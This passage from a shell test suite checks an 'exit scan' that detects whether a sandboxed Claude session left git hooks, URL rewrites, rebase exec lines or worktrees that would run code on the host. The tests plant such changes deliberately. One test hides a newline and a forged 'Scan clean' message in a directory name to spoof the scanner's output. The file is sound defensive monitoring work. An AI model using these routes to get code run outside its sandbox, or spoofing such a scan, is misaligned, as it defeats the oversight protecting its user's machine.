  [[ "$output" == *"~ remote $SCAN_WS/mirror-later  dir "* ]]
}

@test "exit scan Q-096: pushInsteadOf, a pushurl rewritten by insteadOf, a rewritten path-valued pushRemote" {
  scan_repo
  local br; br="$(git -C "$SCAN_WS" symbolic-ref --short HEAD)"
  git -C "$SCAN_WS" config "branch.$br.pushRemote" alias/b
  git -C "$SCAN_WS" config "url.$SCAN_WS/br-.insteadOf" alias/
  git -C "$SCAN_WS" remote add p https://p.invalid/repo
  git -C "$SCAN_WS" config "url.$SCAN_WS/pm-.pushInsteadOf" https://p.invalid/
  git -C "$SCAN_WS" remote add q https://q.invalid/x
  git -C "$SCAN_WS" config remote.q.pushurl https://qq.invalid/repo
  git -C "$SCAN_WS" config "url.$SCAN_WS/qq-.insteadOf" https://qq.invalid/
  rewrite_plant "$SCAN_WS/pm-repo" "$SCAN_WS/qq-repo" "$SCAN_WS/br-b"
}

@test "exit scan Q-096: overlapping prefixes: every matching rule is walked, not only git's longest" {
  scan_repo
  git -C "$SCAN_WS" remote add o https://o.invalid/repo
  git -C "$SCAN_WS" config "url.$SCAN_WS/short-.insteadOf" https://o.invalid/
  git -C "$SCAN_WS" config "url.$SCAN_WS/long-.insteadOf" https://o.invalid/re
  rewrite_plant "$SCAN_WS/short-repo" "$SCAN_WS/long-po"
}

@test "exit scan Q-096: a rewrite inside an embedded repo resolves in that repo's working tree" {
  scan_repo
  local e="$SCAN_WS/vendor/e"
  git init -q "$e"
  git -C "$e" remote add up up:r.git
  git -C "$e" config url.mirrors/.insteadOf up:
  rewrite_plant "$e/mirrors/r.git"
}

@test "exit scan Q-096: YOUR global rule rewrites a repo URL; a repo rule rewrites YOUR own remote" {
  scan_repo
  export GIT_CONFIG_GLOBAL="$TEST_TMPDIR/host.gitconfig"
  git config --global "url.$SCAN_WS/g-.insteadOf" gh:
  git -C "$SCAN_WS" remote add o gh:repo
  git config --global remote.mine.url https://mine.invalid/repo
  git -C "$SCAN_WS" config "url.$SCAN_WS/m-.insteadOf" https://mine.invalid/
  rewrite_plant "$SCAN_WS/g-repo" "$SCAN_WS/m-repo"
}

@test "exit scan Q-096: a non-local rewritten URL is not walked; a relative one refuses the worktree note" {
  scan_repo
  git -C "$SCAN_WS" remote add o https://example.invalid/repo
  git -C "$SCAN_WS" config url.ssh://host.invalid/.insteadOf https://example.invalid/
  git -C "$SCAN_WS" config url.host.invalid:.insteadOf https://example.invalid/r
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  [[ $'\n'"$before" != *$'\n'F$'\t'remote$'\t'* ]]
  # Your rule rewriting an ssh-form URL to a relative path: git resolves it in
  # the new worktree's tree, so the worktree is a finding, not a note.
  export GIT_CONFIG_GLOBAL="$TEST_TMPDIR/host.gitconfig"
  git config --global url.vendor/.insteadOf x:
  git -C "$SCAN_WS" remote add v x:r.git
  before="$(git_exec_snapshot "$SCAN_WS")"
  std_wt agent-x
  run git_exit_scan "$SCAN_WS" "$before"
  warns_listing_wt
}

@test "exit scan Q-096: the prefix match is byte-wise, as git's, under a UTF-8 locale" {
  scan_repo
  export LC_ALL=C.utf8
  git -C "$SCAN_WS" remote add o $'\xc3\xa9vil'
  # A value ending mid-character: git cuts after its byte; a character count would not.
  git -C "$SCAN_WS" config "url.$SCAN_WS/x-.insteadOf" $'\xc3'
  local t="$SCAN_WS/x-"$'\xa9vil' before
  git init -q --bare "$t"
  before="$(git_exec_snapshot "$SCAN_WS")"
  plant_hook "$t/hooks" pre-receive
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  # %q quotes the whole path as $'…' here, so no trailing space to match.
  [[ "$output" == *"+ hook "*"vil/hooks/pre-receive"* ]]
}

@test "exit scan Q-096: under a UTF-8 locale a name ending mid-character does not hide the next entry" {
  scan_repo
  export LC_ALL=C.utf8
  local before n
  # A legacy remotes file whose first URL ends mid-character keeps its second.
  mkdir "$SCAN_WS/.git/remotes"; printf 'URL: x\xc3\nURL: ./l.git\n' > "$SCAN_WS/.git/remotes/up"
  git init -q --bare "$SCAN_WS/l.git"; before="$(git_exec_snapshot "$SCAN_WS")"
  # Several, so at least one follows the odd name in find's order.
  for n in $'a\xc3' pre-push pre-commit post-checkout; do plant_hook "$SCAN_WS/.git/hooks" "$n"; done
  plant_hook "$SCAN_WS/l.git/hooks" pre-receive
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  for n in .git/hooks/pre-push .git/hooks/pre-commit .git/hooks/post-checkout l.git/hooks/pre-receive; do
    [[ "$output" == *"+ hook $SCAN_WS/$n "* ]]; done
}

@test "exit scan Q-096: rules and URLs holding tabs are not merged with others" {
  scan_repo
  git -C "$SCAN_WS" remote add r $'b\tcEVIL'
  git -C "$SCAN_WS" config "url.sub/a"$'\t'"b.insteadOf" c
  git -C "$SCAN_WS" config url.sub/a.insteadOf $'b\tc'
  mkdir -p "$SCAN_WS/sub"
  rewrite_plant "$SCAN_WS/sub/aEVIL"
}

@test "exit scan Q-096: under a UTF-8 locale rules whose characters, not bytes, line up are kept apart" {
  scan_repo
  export LC_ALL=C.utf8
  # Same character count and joined bytes, split differently: one key per rule.
  git -C "$SCAN_WS" remote add o cEVIL
  git -C "$SCAN_WS" config "url.sub/a"$'\xc3'".insteadOf" $'\xa9c'
  git -C "$SCAN_WS" config "url.sub/a"$'\xc3\xa9'".insteadOf" c
  local t="$SCAN_WS/sub/a"$'\xc3\xa9'"EVIL" before
  mkdir -p "$SCAN_WS/sub"; git init -q --bare "$t"
  before="$(git_exec_snapshot "$SCAN_WS")"
  plant_hook "$t/hooks" pre-receive
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ hook "*"EVIL/hooks/pre-receive"* ]]
}

@test "exit scan Q-096: past any insteadOf cap, the exit scan fails as unsafe" {
  scan_repo
  git -C "$SCAN_WS" remote add o https://o.invalid/repo
  git -C "$SCAN_WS" config "url.$SCAN_WS/a-.insteadOf" https://o.invalid/
  git -C "$SCAN_WS" config "url.$SCAN_WS/b-.insteadOf" https://o.invalid/
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  # shellcheck disable=SC2034  # read by _snap_pairs_ok (sourced)
  GIT_EXIT_SCAN_MAX_REWRITE_PAIRS=1
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 2 ]
  [[ "$output" == *"more than 1 remote URL and insteadOf rule pairs to compare (1 URLs, 2 rules so far)"* ]]
  # shellcheck disable=SC2034  # read by _snap_pairs_ok / _snap_match (sourced)
  GIT_EXIT_SCAN_MAX_REWRITE_PAIRS=100000 GIT_EXIT_SCAN_MAX_REWRITE_TARGETS=1
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 2 ]
  [[ "$output" == *"more than 1 URLs rewritten by insteadOf rules to walk (1 URLs, 2 rules so far)"* ]]
  # shellcheck disable=SC2034  # read by _snap_key (sourced)
  GIT_EXIT_SCAN_MAX_REWRITE_TARGETS=2000 GIT_EXIT_SCAN_MAX_REWRITE_BYTES=10
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 2 ]
  [[ "$output" == *"an insteadOf rule over 10 bytes ("*"): too long to compare"* ]]
}

@test "exit scan N3: a relative remote path with a colon after a slash is local, and walked" {
  scan_repo
  mkdir -p "$SCAN_WS/sub"; git init -q --bare "$SCAN_WS/sub/a:b"
  git -C "$SCAN_WS" remote add r sub/a:b
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  plant_hook "$SCAN_WS/sub/a:b/hooks" post-receive
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ hook $SCAN_WS/sub/a:b/hooks/post-receive "* ]]
}

@test "exit scan N4: legacy .git/remotes and .git/branches files are recorded and their targets walked" {
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  git init -q --bare "$SCAN_WS/.cache-b"
  plant_hook "$SCAN_WS/.cache-b/hooks" post-receive
  mkdir -p "$SCAN_WS/.git/remotes" "$SCAN_WS/.git/branches"
  printf 'URL: ./.cache-b\n' > "$SCAN_WS/.git/remotes/upstream"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ legacy-remote $SCAN_WS/.git/remotes/upstream "* ]]
  [[ "$output" == *"+ hook $SCAN_WS/.cache-b/hooks/post-receive "* ]]
  # A remotes file present at launch: a hook planted in its target is found.
  printf './.cache-c#main\n' > "$SCAN_WS/.git/branches/up"
  git init -q --bare "$SCAN_WS/.cache-c"
  before="$(git_exec_snapshot "$SCAN_WS")"
  plant_hook "$SCAN_WS/.cache-c/hooks" pre-receive
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ hook $SCAN_WS/.cache-c/hooks/pre-receive "* ]]
  no_ran
}

@test "exit scan N11: YOUR relative global hooksPath is walked inside a submodule's working tree" {
  make_repo "$TEST_TMPDIR/subsrc"
  scan_repo
  git -C "$SCAN_WS" -c protocol.file.allow=always submodule add -q "$TEST_TMPDIR/subsrc" sm
  git -C "$SCAN_WS" -c commit.gpgsign=false commit -qm sm
  export GIT_CONFIG_GLOBAL="$TEST_TMPDIR/host.gitconfig"
  git config --global core.hooksPath .githooks
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  plant_hook "$SCAN_WS/sm/.githooks" pre-commit
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ hook $SCAN_WS/sm/.githooks/pre-commit "* ]]
  no_ran
}

@test "exit scan N12: an exec line added to an in-progress rebase's todo list is a finding" {
  scan_repo
  echo 2 >> "$SCAN_WS/file.txt"; git -C "$SCAN_WS" -c commit.gpgsign=false commit -qam two
  echo 3 >> "$SCAN_WS/file.txt"; git -C "$SCAN_WS" -c commit.gpgsign=false commit -qam three
  # A rebase already stopped at launch (the baseline holds its todo list)...
  (cd "$SCAN_WS" && GIT_SEQUENCE_EDITOR="sed -i '1s/^pick/edit/'" \
     git -c commit.gpgsign=false rebase -q -i HEAD~2) >/dev/null 2>&1 || true
  [ -f "$SCAN_WS/.git/rebase-merge/git-rebase-todo" ]
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  # ...and the session appends an exec line.
  printf 'exec touch %s/ran/rebase-exec\n' "$TEST_TMPDIR" >> "$SCAN_WS/.git/rebase-merge/git-rebase-todo"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"~ sequencer $SCAN_WS/.git/rebase-merge/git-rebase-todo "* ]]
  no_ran
}

@test "exit scan keys include every alternative of install.sh's refusal list" {
  local re alt
  local -a alts
  re="$(sed -n "s/^GIT_EXEC_KEYS_RE='\^(\(.*\))'\$/\1/p" "$CONFIG_SRC/install.sh")"
  [ -n "$re" ]
  IFS='|' read -ra alts <<< "$re"
  [ "${#alts[@]}" -ge 4 ]
  for alt in "${alts[@]}"; do
    [[ "$GIT_EXIT_SCAN_KEYS_RE" == *"|$alt|"* || "$GIT_EXIT_SCAN_KEYS_RE" == *"($alt|"* ]] \
      || { echo "missing from GIT_EXIT_SCAN_KEYS_RE: $alt"; return 1; }
  done
}

@test "a launch whose session plants a hook exits 3 and names it" {
  make_repo "$TEST_TMPDIR/proj"
  bless_manifest >/dev/null
  smart_devcontainer_stub
  local ws; ws="$(git -C "$TEST_TMPDIR/proj" rev-parse --show-toplevel)"
  # Wrap the stub: the `claude` exec plants a hook, as a session would.
  mv "$TEST_TMPDIR/bin/devcontainer" "$TEST_TMPDIR/bin/devcontainer.inner"
  cat > "$TEST_TMPDIR/bin/devcontainer" <<STUB
#!/usr/bin/env bash
if [ "\${*: -1}" = claude ]; then
  printf '#!/bin/sh\n' > "$ws/.git/hooks/pre-push"
  chmod +x "$ws/.git/hooks/pre-push"
fi
exec "$TEST_TMPDIR/bin/devcontainer.inner" "\$@"
STUB
  chmod +x "$TEST_TMPDIR/bin/devcontainer"
  STUB_IMAGE_HASH="$(blessed_hash)"
  STUB_FP="$(ws_fingerprint "$ws")"
  export STUB_IMAGE_HASH STUB_FP
  run bash "$CONFIG_SRC/cc-isolated.sh" "$TEST_TMPDIR/proj"
  [ "$status" -eq 3 ]
  grep -q '^devcontainer exec .* claude$' "$DC_LOG"
  [[ "$output" == *"hook $ws/.git/hooks/pre-push "* ]]
}

@test "a launch refuses to start when .git cannot be snapshotted" {
  make_repo "$TEST_TMPDIR/proj"
  bless_manifest >/dev/null
  smart_devcontainer_stub
  local ws; ws="$(git -C "$TEST_TMPDIR/proj" rev-parse --show-toplevel)"
  # A .git that is a directory without a config: resolve_workspace still finds
  # the repo from the parent's view, the snapshot cannot.
  mv "$ws/.git/config" "$TEST_TMPDIR/config.bak"
  run bash "$CONFIG_SRC/cc-isolated.sh" "$TEST_TMPDIR/proj"
  [ "$status" -eq 1 ]
  [[ "$output" == *"could not snapshot"* ]]
  run ! grep -q 'devcontainer up' "$DC_LOG"
}

# --- Exit scan regressions from the iteration-3 fact-check (docs/reviews/
# code-fact-check-report-r{1,2,3}.md at a42e37f): E6/E8 in r1, relremote in r3.

# session_stub <ws> <commands>: the devcontainer stub, with <commands> run where
# the session's `claude` exec would run (a plant, a marker, a sleep).
session_stub() {
  bless_manifest >/dev/null
  smart_devcontainer_stub
  mv "$TEST_TMPDIR/bin/devcontainer" "$TEST_TMPDIR/bin/devcontainer.inner"
  cat > "$TEST_TMPDIR/bin/devcontainer" <<STUB
#!/usr/bin/env bash
if [ "\${*: -1}" = claude ]; then
$2
fi
exec "$TEST_TMPDIR/bin/devcontainer.inner" "\$@"
STUB
  chmod +x "$TEST_TMPDIR/bin/devcontainer"
  STUB_IMAGE_HASH="$(blessed_hash)"
  STUB_FP="$(ws_fingerprint "$1")"
  export STUB_IMAGE_HASH STUB_FP
}

@test "exit scan E6: a newline in a repointed common dir's name cannot forge a line (exit and launch)" {
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  local n=$'x\n  Scan clean: nothing changed, safe to run git'
  mkdir -p "$SCAN_WS/$n"
  ln -s "$SCAN_WS/$n" "$SCAN_WS/lnk"
  echo "../lnk" > "$SCAN_WS/.git/commondir"
  run git_exit_scan "$SCAN_WS" "$before"
  echo "$output"
  [ "$status" -eq 2 ]
  [[ "$output" == *"no git config at $SCAN_WS/x?  Scan clean: nothing changed, safe to run git/config"* ]]
  run grep -c '^ *Scan clean' <<< "$output"
  [ "$output" -eq 0 ]
  # The launch baseline's reason (printed by main) is the same single line.
  git_exec_snapshot "$SCAN_WS" 2> "$TEST_TMPDIR/err" && return 1
  [ "$(wc -l < "$TEST_TMPDIR/err")" -eq 1 ]
}

@test "exit scan E6: an unreadable .git file's read error is not printed raw" {
  not_root
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  mv "$SCAN_WS/.git" "$TEST_TMPDIR/gd"
  echo "gitdir: $TEST_TMPDIR/gd" > "$SCAN_WS/.git"; chmod 000 "$SCAN_WS/.git"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 2 ]
  [[ "$output" == *"cannot locate the git directory of $SCAN_WS"* ]]
  [[ "$output" != *"Permission denied"* ]]
}

@test "logical_workspace: the checkout by the (symlinked) route it was reached on" {
  mkdir -p "$TEST_TMPDIR/real"
  make_repo "$TEST_TMPDIR/real/proj"
  mkdir -p "$TEST_TMPDIR/real/proj/sub"
  ln -s real "$TEST_TMPDIR/lnk"
  local ws; ws="$(git -C "$TEST_TMPDIR/lnk/proj" rev-parse --show-toplevel)"
  [ "$ws" = "$(cd "$TEST_TMPDIR/real/proj" && pwd -P)" ]   # git reports it physical
  [ "$(logical_workspace "$TEST_TMPDIR/lnk/proj" "$ws")" = "$TEST_TMPDIR/lnk/proj" ]
  [ "$(logical_workspace "$TEST_TMPDIR/lnk/proj/sub" "$ws")" = "$TEST_TMPDIR/lnk/proj" ]
  [ "$(cd "$TEST_TMPDIR/lnk/proj/sub" && logical_workspace "" "$ws")" = "$TEST_TMPDIR/lnk/proj" ]
  [ "$(logical_workspace "$ws" "$ws")" = "$ws" ]
  [ -z "$(logical_workspace "$TEST_TMPDIR" "$ws")" ]
}

@test "exit scan E8: YOUR includeIf gitdir: naming the checkout by a symlinked route is walked" {
  mkdir -p "$TEST_TMPDIR/real"
  make_repo "$TEST_TMPDIR/real/proj"
  ln -s real "$TEST_TMPDIR/lnk"
  local ws lws; ws="$(git -C "$TEST_TMPDIR/real/proj" rev-parse --show-toplevel)"
  mkdir -p "$TEST_TMPDIR/ran"
  export GIT_CONFIG_GLOBAL="$TEST_TMPDIR/host.gitconfig"
  printf '[core]\n\thooksPath = .hk\n' > "$TEST_TMPDIR/w.gitconfig"
  git config --global "includeIf.gitdir:$TEST_TMPDIR/lnk/proj/.path" w.gitconfig
  # Host git run from the symlinked route takes it; from the physical one, not.
  [ "$(cd "$TEST_TMPDIR/lnk/proj" && git config core.hooksPath)" = .hk ]
  lws="$(logical_workspace "$TEST_TMPDIR/lnk/proj" "$ws")"
  local before; before="$(git_exec_snapshot "$ws" "$lws")"
  [[ "$before" == *"hooksdir"$'\t'"$ws/.hk"$'\t'"missing"* ]]
  plant_hook "$ws/.hk" pre-commit
  run git_exit_scan "$ws" "$before" "$lws"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ hook $ws/.hk/pre-commit "* ]]
  no_ran
  # A trailing-slash pattern through a ~ route matches too (r1 e8's form).
  export HOME="$TEST_TMPDIR"
  export GIT_CONFIG_GLOBAL="$TEST_TMPDIR/host2.gitconfig"
  git config --global "includeIf.gitdir:~/lnk/proj/.path" "$TEST_TMPDIR/w.gitconfig"
  [ "$(cd "$TEST_TMPDIR/lnk/proj" && git config core.hooksPath)" = .hk ]
  before="$(git_exec_snapshot "$ws" "$lws")"
  [[ "$before" == *"$ws/.hk"* ]]
}

@test "exit scan E8: a launch from a symlinked route passes that route to both snapshots" {
  mkdir -p "$TEST_TMPDIR/real"
  make_repo "$TEST_TMPDIR/real/proj"
  ln -s real "$TEST_TMPDIR/lnk"
  local ws; ws="$(git -C "$TEST_TMPDIR/real/proj" rev-parse --show-toplevel)"
  export GIT_CONFIG_GLOBAL="$TEST_TMPDIR/host.gitconfig"
  printf '[core]\n\thooksPath = .hk\n' > "$TEST_TMPDIR/w.gitconfig"
  git config --global "includeIf.gitdir:$TEST_TMPDIR/lnk/proj/.path" "$TEST_TMPDIR/w.gitconfig"
  session_stub "$ws" "mkdir -p '$ws/.hk'; printf '#!/bin/sh\n' > '$ws/.hk/pre-commit'; chmod +x '$ws/.hk/pre-commit'"
  run bash "$CONFIG_SRC/cc-isolated.sh" "$TEST_TMPDIR/lnk/proj"
  echo "$output"
  [ "$status" -eq 3 ]
  [[ "$output" == *"+ hook $ws/.hk/pre-commit "* ]]
}

@test "exit scan relremote: an embedded repo's relative local remote resolves in that repo" {
  scan_repo
  make_repo "$SCAN_WS/sub"
  git init -q --bare "$SCAN_WS/sub/hooked.git"
  git init -q --bare "$SCAN_WS/sub/pd.git"
  git init -q --bare "$SCAN_WS/sub/legacy.git"
  git -C "$SCAN_WS/sub" remote add origin ./hooked.git
  git -C "$SCAN_WS/sub" config remote.pushDefault ./pd.git
  mkdir -p "$SCAN_WS/sub/.git/remotes"
  printf 'URL: ./legacy.git\n' > "$SCAN_WS/sub/.git/remotes/old"
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  local r
  for r in hooked pd legacy; do
    plant_hook "$SCAN_WS/sub/$r.git/hooks" post-receive
  done
  run git_exit_scan "$SCAN_WS" "$before"
  echo "$output"
  [ "$status" -eq 1 ]
  for r in hooked pd legacy; do
    [[ "$output" == *"+ hook $SCAN_WS/sub/$r.git/hooks/post-receive "* ]]
  done
  no_ran
  # The hooks-off push warning no longer lists filters (a push runs none).
  [[ "$output" != *"filters"* ]]
  [[ "$output" == *"remote.*.receivepack"* ]]
  # And host git agrees: a push from sub runs the planted hook.
  git -C "$SCAN_WS/sub" push -q origin HEAD:refs/heads/m 2>/dev/null
  [ -e "$TEST_TMPDIR/ran/hook-post-receive" ]
}

@test "exit scan size cap: a huge (sparse) planted hook fails the scan fast as unsafe, unhashed" {
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  truncate -s 100G "$SCAN_WS/.git/hooks/pre-push"; chmod +x "$SCAN_WS/.git/hooks/pre-push"
  local t0=$SECONDS
  run git_exit_scan "$SCAN_WS" "$before"
  [ $((SECONDS - t0)) -lt 20 ]
  echo "$output"
  [ "$status" -eq 2 ]
  [[ "$output" == *"$SCAN_WS/.git/hooks/pre-push is too large to hash (107374182400 bytes"*"treat the checkout as unsafe"* ]]
}

@test "exit scan size cap: past the total to hash, the scan fails as unsafe" {
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  # shellcheck disable=SC2034  # read by _snap_size_ok (sourced)
  GIT_EXIT_SCAN_MAX_TOTAL_BYTES=100
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 2 ]
  [[ "$output" == *"more than 100 bytes to hash"* ]]
}

@test "a Ctrl-C during the exit scan exits 4, saying the scan did not finish" {
  make_repo "$TEST_TMPDIR/proj"
  local ws; ws="$(git -C "$TEST_TMPDIR/proj" rev-parse --show-toplevel)"
  session_stub "$ws" "touch '$TEST_TMPDIR/claude-done'"
  # sha256sum stalls once the session is over (the exit scan), as a huge
  # checkout would.
  local real; real="$(command -v sha256sum)"
  cat > "$TEST_TMPDIR/bin/sha256sum" <<STUB
#!/usr/bin/env bash
if [ -e "$TEST_TMPDIR/claude-done" ]; then touch "$TEST_TMPDIR/scanning"; sleep 60; fi
exec "$real" "\$@"
STUB
  chmod +x "$TEST_TMPDIR/bin/sha256sum"
  # A process group of its own with SIGINT at its default (a background job's is
  # ignored), so the INT reaches the launcher and its children like a terminal's.
  setsid env --default-signal=INT bash "$CONFIG_SRC/cc-isolated.sh" "$TEST_TMPDIR/proj" \
    > "$TEST_TMPDIR/out" 2>&1 &
  local pid=$! _
  for _ in $(seq 100); do [ -e "$TEST_TMPDIR/scanning" ] && break; sleep 0.1; done
  [ -e "$TEST_TMPDIR/scanning" ]
  kill -INT -- "-$pid"
  local st=0; wait "$pid" || st=$?
  cat "$TEST_TMPDIR/out"
  [ "$st" -eq 4 ]
  grep -q 'the exit scan was interrupted, so it checked nothing' "$TEST_TMPDIR/out"
}

# --- Exit scan: linked worktrees in git's standard layout (Q-094 [1]) ------------
# A worktree left in the layout `git worktree add` writes is one note and status
# 0; any other shape, or anything else changed, still warns (status 1).

# std_wt <name>: a worktree at <ws>/.claude/worktrees/<name>, as an agent leaves
# one. Sets STD_WT and STD_P (its private git dir).
std_wt() {
  git -C "$SCAN_WS" worktree add -q "$SCAN_WS/.claude/worktrees/$1" -b "wt-$1"
  STD_WT="$SCAN_WS/.claude/worktrees/$1"
  STD_P="$SCAN_WS/.git/worktrees/$1"
}

# warns_listing_wt: the full warning, which still lists the worktree.
warns_listing_wt() {
  [ "$status" -eq 1 ]
  [[ "$output" == *"WARNING: this session changed what HOST git reads"* ]]
  [[ "$output" == *"dotgit $STD_WT/.git "* ]]
  [[ "$output" != *"note:"* ]]
}

@test "exit scan Q-094: a new worktree in git's standard layout is one note and status 0; plus a plant, a warning" {
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  std_wt agent-x
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 0 ]
  [ "$(printf '%s\n' "$output" | wc -l)" -eq 1 ]
  [[ "$output" == "note: exit scan: only linked worktrees in git's standard layout changed (added: agent-x)."* ]]
  # Plus an unrelated plant: the full warning, listing both.
  plant_hook "$SCAN_WS/.git/hooks" pre-push
  run git_exit_scan "$SCAN_WS" "$before"
  warns_listing_wt
  [[ "$output" == *"+ hook $SCAN_WS/.git/hooks/pre-push "* ]]
  no_ran
}

@test "exit scan Q-094: the container's /workspace form is accepted unless it is another host dir" {
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  std_wt agent-x
  GIT_EXIT_SCAN_CONTAINER_WS="$TEST_TMPDIR/cws"
  printf 'gitdir: %s/.git/worktrees/agent-x\n' "$GIT_EXIT_SCAN_CONTAINER_WS" > "$STD_WT/.git"
  printf '%s/.claude/worktrees/agent-x/.git\n' "$GIT_EXIT_SCAN_CONTAINER_WS" > "$STD_P/gitdir"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 0 ]
  # A host whose checkout really is at the container path: the same dir.
  ln -s "$SCAN_WS" "$GIT_EXIT_SCAN_CONTAINER_WS"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 0 ]
  # Some other directory there: host git in the worktree would read it.
  rm "$GIT_EXIT_SCAN_CONTAINER_WS"
  mkdir -p "$GIT_EXIT_SCAN_CONTAINER_WS/.git/worktrees/agent-x"
  run git_exit_scan "$SCAN_WS" "$before"
  warns_listing_wt
}

@test "exit scan Q-094: YOUR relative hooksPath is walked in a container-form worktree too" {
  scan_repo
  export GIT_CONFIG_GLOBAL="$TEST_TMPDIR/host.gitconfig"
  git config --global core.hooksPath .githooks
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  std_wt agent-x
  GIT_EXIT_SCAN_CONTAINER_WS="$TEST_TMPDIR/cws"
  printf 'gitdir: %s/.git/worktrees/agent-x\n' "$GIT_EXIT_SCAN_CONTAINER_WS" > "$STD_WT/.git"
  printf '%s/.claude/worktrees/agent-x/.git\n' "$GIT_EXIT_SCAN_CONTAINER_WS" > "$STD_P/gitdir"
  plant_hook "$STD_WT/.githooks" pre-commit
  run git_exit_scan "$SCAN_WS" "$before"
  warns_listing_wt
  [[ "$output" == *"$STD_WT/.githooks/pre-commit"* ]]
  # What the note would have hidden: git worktree repair points .git here.
  git -C "$STD_WT" worktree repair 2>/dev/null || git -C "$SCAN_WS" worktree repair "$STD_WT"
  [ "$(cat "$STD_WT/.git")" = "gitdir: $STD_P" ]
}

@test "exit scan Q-094: a removed standard worktree is a note; a half-removed one warns" {
  scan_repo
  std_wt agent-x
  std_wt agent-y
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  git -C "$SCAN_WS" worktree remove "$STD_WT"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 0 ]
  [[ "$output" == *"(removed: agent-y)."* ]]
  std_wt agent-z
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 0 ]
  [[ "$output" == *"(added: agent-z; removed: agent-y). Removed ones' git dir and .git file are gone, and added ones take config"* ]]
  # agent-x's working tree deleted without a prune: its git dir stays.
  rm -rf "$SCAN_WS/.claude/worktrees/agent-x"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"- dotgit $SCAN_WS/.claude/worktrees/agent-x/.git "* ]]
  # Its git dir made invisible to the scan (no HEAD, no commondir) but kept.
  rm "$SCAN_WS/.git/worktrees/agent-x/HEAD" "$SCAN_WS/.git/worktrees/agent-x/commondir"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  rm -rf "$SCAN_WS/.git/worktrees/agent-x"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 0 ]
}

@test "exit scan Q-094: a removal whose old working tree now looks like a git dir warns" {
  scan_repo
  std_wt agent-y
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  git -C "$SCAN_WS" worktree remove "$STD_WT"
  # Control: the old directory back, holding ordinary files only.
  mkdir -p "$STD_WT/objects"; echo x > "$STD_WT/notes.txt"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 0 ]
  [[ "$output" == *"(removed: agent-y). Removed ones' git dir and .git file are gone, so this is not a finding."* ]]
  # A bare-repo layout (HEAD next to objects/) in its place.
  echo 'ref: refs/heads/main' > "$STD_WT/HEAD"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"WARNING: this session changed what HOST git reads"* ]]
  [[ "$output" == *"- dotgit $STD_WT/.git "* ]]
  [[ "$output" != *"note:"* ]]
  # A commondir file alone (a linked-worktree git dir layout) too.
  rm -rf "$STD_WT"; mkdir -p "$STD_WT"; echo ../.. > "$STD_WT/commondir"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" != *"note:"* ]]
  rm -rf "$STD_WT"
  # Its parent swapped for a link to a dir outside the checkout that holds a
  # repo at the old path: find records nothing there, the .git check warns.
  local wts="$SCAN_WS/.claude/worktrees"
  mkdir -p "$TEST_TMPDIR/outside"; mv "$wts"/* "$TEST_TMPDIR/outside/" 2>/dev/null || true
  rmdir "$wts"; ln -s "$TEST_TMPDIR/outside" "$wts"
  git init -q --bare "$TEST_TMPDIR/outside/agent-y/.git"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" != *"note:"* ]]
  rm -rf "$TEST_TMPDIR/outside/agent-y"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 0 ]
  rm "$wts"; mkdir -p "$wts"
  # A working tree whose path %q can only write as $'…' is not decoded: warns.
  local odd="$SCAN_WS/odd
dir/agent-n"
  git -C "$SCAN_WS" worktree add -q "$odd" -b wt-odd
  before="$(git_exec_snapshot "$SCAN_WS")"
  git -C "$SCAN_WS" worktree remove "$odd"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" != *"note:"* ]]
}

@test "_snap_unq: inverts printf %q's backslash form; other forms decline" {
  local s bs='\' sq="'"
  for s in plain/path "a b/c" "x${bs}y" "~t" "q${sq}uote" "semi;&|" "*?[]"; do
